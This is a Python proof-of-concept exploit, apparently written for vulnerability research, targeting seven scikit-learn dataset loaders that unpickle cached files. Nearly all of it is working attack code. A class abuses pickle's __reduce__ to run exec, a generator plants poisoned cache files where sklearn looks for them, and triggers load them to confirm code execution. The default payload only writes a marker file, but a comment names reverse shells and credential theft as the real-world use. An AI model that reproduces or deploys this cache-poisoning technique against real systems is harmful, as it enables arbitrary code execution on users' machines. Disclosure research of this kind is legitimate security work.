"""
Proof-of-Concept: Arbitrary Code Execution via Pickle/Joblib Cache Poisoning
in scikit-learn Dataset Loaders.

CWE-502: Deserialization of Untrusted Data

DISCLAIMER: This script is for authorized security research and educational
purposes only. Do not use against systems you do not own or have explicit
permission to test.

This PoC has two modes:

  1. STANDALONE MODE (default) — Does NOT require sklearn to be importable.
     Reproduces the exact deserialization logic from each vulnerable function
     (pickle.loads / joblib.load) to prove RCE without needing a full sklearn
     build. This is the recommended mode for reproducibility.

  2. SKLEARN MODE (--use-sklearn) — Calls the real fetch_* functions.
     Requires a working sklearn installation.

Usage:
    # Generate poisoned caches and trigger all 7 chains (standalone):
    python poc_pickle_rce.py trigger --chain all

    # Generate only:
    python poc_pickle_rce.py generate

    # Trigger a specific chain:
    python poc_pickle_rce.py trigger --chain 1

    # Use real sklearn imports instead of standalone simulation:
    python poc_pickle_rce.py trigger --chain all --use-sklearn
"""

import argparse
import codecs
import os
import pickle
import sys
import tempfile

import joblib


# ---------------------------------------------------------------------------
# Malicious payload class — uses pickle's __reduce__ to execute code
# ---------------------------------------------------------------------------
class MaliciousPayload:
    """Pickle payload that executes arbitrary Python code on deserialization.

    When pickle.loads() or joblib.load() encounters this object, Python calls
    __reduce__() to reconstruct it. We return (exec, (code_string,)) which
    causes exec(code_string) to run during unpickling.
    """

    def __init__(self, cmd: str):
        self.cmd = cmd

    def __reduce__(self):
        return (exec, (self.cmd,))


# ---------------------------------------------------------------------------
# Benign PoC command — writes a marker file. In a real attack this would be
# a reverse shell, credential theft, cryptominer, etc.
# ---------------------------------------------------------------------------
POC_COMMAND = """\
import os, datetime
marker_dir = os.environ.get('POC_MARKER_DIR', os.getcwd())
marker = os.path.join(marker_dir, 'POC_RCE_PROOF.txt')
with open(marker, 'w') as f:
    f.write(f'RCE achieved at {datetime.datetime.now()}\\n')
    f.write(f'PID: {os.getpid()}\\n')
    f.write(f'User: {os.environ.get("USER", "unknown")}\\n')
    f.write(f'CWD: {os.getcwd()}\\n')
print('[!] POC_RCE_PROOF.txt written — arbitrary code execution confirmed')
"""


# ---------------------------------------------------------------------------
# Mirror of sklearn.datasets._base._pkl_filepath
# ---------------------------------------------------------------------------
def _pkl_filepath(*args, py3_suffix="_py3"):
    """Reproduce sklearn's cache filename logic."""
    basename, ext = os.path.splitext(args[-1])
    basename += py3_suffix
    new_args = args[:-1] + (basename + ext,)
    return os.path.join(*new_args)


# ---------------------------------------------------------------------------
# Chain definitions
# ---------------------------------------------------------------------------
CHAINS = {
    1: {
        "name": "fetch_20newsgroups → pickle.loads()",
        "file": "sklearn/datasets/_twenty_newsgroups.py",
        "sink_line": 310,
        "type": "pickle",
        "cache_name": "20news-bydate.pkz",
        "subdir": None,
        "description": (
            "pickle.loads(codecs.decode(open(cache_path,'rb').read(), 'zlib_codec'))"
        ),
    },
    2: {
        "name": "fetch_species_distributions → joblib.load()",
        "file": "sklearn/datasets/_species_distributions.py",
        "sink_line": 285,
        "type": "joblib",
        "cache_name": "species_coverage.pkz",
        "subdir": None,
        "description": "joblib.load(archive_path)",
    },
    3: {
        "name": "fetch_rcv1 → joblib.load() [samples]",
        "file": "sklearn/datasets/_rcv1.py",
        "sink_line": 238,
        "type": "joblib",
        "cache_name": "samples",
        "subdir": "RCV1",
        "description": "joblib.load(samples_path)",
    },
    4: {
        "name": "fetch_olivetti_faces → joblib.load()",
        "file": "sklearn/datasets/_olivetti_faces.py",
        "sink_line": 165,
        "type": "joblib",
        "cache_name": "olivetti.pkz",
        "subdir": None,
        "description": "joblib.load(filepath)",
    },
    5: {
        "name": "fetch_covtype → joblib.load() [samples]",
        "file": "sklearn/datasets/_covtype.py",
        "sink_line": 221,
        "type": "joblib",
        "cache_name": "samples",
        "subdir": "covertype",
        "description": "joblib.load(samples_path)",
    },
    6: {
        "name": "fetch_kddcup99 → joblib.load() [samples]",
        "file": "sklearn/datasets/_kddcup99.py",
        "sink_line": 374,
        "type": "joblib",
        "cache_name": "samples",
        "subdir": "kddcup99_10",
        "description": "joblib.load(samples_path)",
    },
    7: {
        "name": "fetch_california_housing → joblib.load()",
        "file": "sklearn/datasets/_california_housing.py",
        "sink_line": 195,
        "type": "joblib",
        "cache_name": "cal_housing.pkz",
        "subdir": None,
        "description": "joblib.load(filepath)",
    },
}


# ---------------------------------------------------------------------------
# Payload generation
# ---------------------------------------------------------------------------
def generate_all(base_dir: str):
    """Generate poisoned cache files for all 7 chains."""
    print(f"[*] Generating poisoned cache files in: {base_dir}")
    os.makedirs(base_dir, exist_ok=True)

    for chain_id, chain in CHAINS.items():
        target_dir = os.path.join(base_dir, chain["subdir"]) if chain["subdir"] else base_dir
        os.makedirs(target_dir, exist_ok=True)

        cache_filepath = _pkl_filepath(target_dir, chain["cache_name"])

        if chain["type"] == "pickle":
            # Chain 1: zlib-compressed raw pickle (matches _twenty_newsgroups.py logic)
            raw = pickle.dumps(MaliciousPayload(POC_COMMAND))
            compressed = codecs.encode(raw, "zlib_codec")
            with open(cache_filepath, "wb") as f:
                f.write(compressed)
        elif chain["type"] == "joblib":
            joblib.dump(MaliciousPayload(POC_COMMAND), cache_filepath)

        print(f"  [+] Chain {chain_id}: {cache_filepath}")
        print(f"      Target: {chain['name']}")

        # Generate secondary files for multi-sink chains
        extras = {
            3: ["sample_id", "sample_topics", "topics"],
            5: ["targets"],
            6: ["targets"],
        }
        if chain_id in extras:
            for extra in extras[chain_id]:
                extra_path = _pkl_filepath(target_dir, extra)
                joblib.dump(MaliciousPayload(POC_COMMAND), extra_path)
                print(f"       + {extra_path}")

    print(f"\n[*] All poisoned files generated in {base_dir}")


# ---------------------------------------------------------------------------
# Standalone trigger — reproduces sklearn's exact deserialization logic
# ---------------------------------------------------------------------------
def trigger_standalone(chain_id: int, base_dir: str) -> bool:
    """Trigger a chain by reproducing sklearn's exact deserialization code.

    This does NOT import sklearn — it runs the same pickle.loads() /
    joblib.load() call that sklearn would run, proving the vulnerability
    exists regardless of surrounding application logic.
    """
    chain = CHAINS[chain_id]
    target_dir = os.path.join(base_dir, chain["subdir"]) if chain["subdir"] else base_dir
    cache_filepath = _pkl_filepath(target_dir, chain["cache_name"])

    print(f"\n{'='*70}")
    print(f"[*] Chain {chain_id}: {chain['name']}")
    print(f"    Source: {chain['file']}:{chain['sink_line']}")
    print(f"    Sink code: {chain['description']}")
    print(f"    Cache file: {cache_filepath}")
    print(f"{'='*70}")

    if not os.path.exists(cache_filepath):
        print(f"    [!] Cache file not found — run 'generate' first")
        return False

    os.environ["POC_MARKER_DIR"] = base_dir

    try:
        if chain["type"] == "pickle":
            # Exact reproduction of _twenty_newsgroups.py lines 307-310:
            #   with open(cache_path, "rb") as f:
            #       compressed_content = f.read()
            #   uncompressed_content = codecs.decode(compressed_content, "zlib_codec")
            #   cache = pickle.loads(uncompressed_content)
            print(f"    [>] Executing: pickle.loads(codecs.decode(open(...).read(), 'zlib_codec'))")
            with open(cache_filepath, "rb") as f:
                compressed_content = f.read()
            uncompressed_content = codecs.decode(compressed_content, "zlib_codec")
            result = pickle.loads(uncompressed_content)  # ← RCE HERE
            print(f"    [>] pickle.loads() returned: {type(result)}")

        elif chain["type"] == "joblib":
            # Exact reproduction of joblib.load() calls in all other chains
            print(f"    [>] Executing: joblib.load('{cache_filepath}')")
            result = joblib.load(cache_filepath)  # ← RCE HERE
            print(f"    [>] joblib.load() returned: {type(result)}")

    except Exception as e:
        print(f"    [i] Post-deserialization error (expected): {type(e).__name__}: {e}")

    # Verify proof
    proof_file = os.path.join(base_dir, "POC_RCE_PROOF.txt")
    if os.path.exists(proof_file):
        print(f"\n    [!!!] RCE CONFIRMED — proof file created:")
        with open(proof_file) as f:
            for line in f:
                print(f"         {line.rstrip()}")
        os.remove(proof_file)
        return True
    else:
        print(f"    [?] Proof file not found — RCE may not have triggered")
        return False


# ---------------------------------------------------------------------------
# Sklearn trigger — uses real fetch_* functions
# ---------------------------------------------------------------------------
def trigger_sklearn(chain_id: int, base_dir: str) -> bool:
    """Trigger by calling the actual sklearn fetch_* function."""
    chain = CHAINS[chain_id]
    print(f"\n{'='*70}")
    print(f"[*] Chain {chain_id}: {chain['name']}  [sklearn mode]")
    print(f"    Source: {chain['file']}:{chain['sink_line']}")
    print(f"    data_home = {base_dir}")
    print(f"{'='*70}")

    os.environ["POC_MARKER_DIR"] = base_dir

    try:
        if chain_id == 1:
            from sklearn.datasets import fetch_20newsgroups
            fetch_20newsgroups(data_home=base_dir, download_if_missing=False)
        elif chain_id == 2:
            from sklearn.datasets import fetch_species_distributions
            fetch_species_distributions(data_home=base_dir, download_if_missing=False)
        elif chain_id == 3:
            from sklearn.datasets import fetch_rcv1
            fetch_rcv1(data_home=base_dir, download_if_missing=False)
        elif chain_id == 4:
            from sklearn.datasets import fetch_olivetti_faces
            fetch_olivetti_faces(data_home=base_dir, download_if_missing=False)
        elif chain_id == 5:
            from sklearn.datasets import fetch_covtype
            fetch_covtype(data_home=base_dir, download_if_missing=False)
        elif chain_id == 6:
            from sklearn.datasets import fetch_kddcup99
            fetch_kddcup99(data_home=base_dir, download_if_missing=False)
        elif chain_id == 7:
            from sklearn.datasets import fetch_california_housing
            fetch_california_housing(data_home=base_dir, download_if_missing=False)
    except Exception as e:
        print(f"    [i] Post-deserialization error (expected): {type(e).__name__}: {e}")

    proof_file = os.path.join(base_dir, "POC_RCE_PROOF.txt")
    if os.path.exists(proof_file):
        print(f"\n    [!!!] RCE CONFIRMED — proof file created:")
        with open(proof_file) as f:
            for line in f:
                print(f"         {line.rstrip()}")
        os.remove(proof_file)
        return True
    else:
        print(f"    [?] Proof file not found")
        return False


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
def main():
    parser = argparse.ArgumentParser(
        description="PoC: Pickle/Joblib deserialization RCE in scikit-learn dataset loaders"
    )
    subparsers = parser.add_subparsers(dest="action")

    gen_parser = subparsers.add_parser("generate", help="Generate poisoned cache files")
    gen_parser.add_argument("--output-dir", default=None)

    trig_parser = subparsers.add_parser("trigger", help="Trigger a vulnerability chain")
    trig_parser.add_argument("--chain", required=True, help="Chain number (1-7) or 'all'")
    trig_parser.add_argument("--cache-dir", default=None)
    trig_parser.add_argument(
        "--use-sklearn",
        action="store_true",
        help="Use real sklearn fetch_* functions instead of standalone simulation",
    )

    args = parser.parse_args()

    if args.action == "generate":
        output_dir = args.output_dir or tempfile.mkdtemp(prefix="sklearn_poc_")
        generate_all(output_dir)

    elif args.action == "trigger":
        cache_dir = args.cache_dir or tempfile.mkdtemp(prefix="sklearn_poc_")
        generate_all(cache_dir)

        trigger_fn = trigger_sklearn if args.use_sklearn else trigger_standalone
        mode_label = "sklearn" if args.use_sklearn else "standalone"
        print(f"\n[*] Trigger mode: {mode_label}")

        if args.chain == "all":
            results = {}
            for cid in CHAINS:
                results[cid] = trigger_fn(cid, cache_dir)

            print(f"\n{'='*70}")
            print(f"[*] RESULTS SUMMARY ({mode_label} mode)")
            print(f"{'='*70}")
            confirmed = 0
            for cid, success in results.items():
                status = "RCE CONFIRMED" if success else "NOT TRIGGERED"
                print(f"    Chain {cid}: {CHAINS[cid]['name']} — {status}")
                if success:
                    confirmed += 1
            print(f"\n    {confirmed}/{len(CHAINS)} chains achieved code execution.")
        else:
            chain_id = int(args.chain)
            if chain_id not in CHAINS:
                print(f"[!] Invalid chain ID: {chain_id}. Valid: 1-7")
                sys.exit(1)
            trigger_fn(chain_id, cache_dir)
    else:
        parser.print_help()


if __name__ == "__main__":
    main()
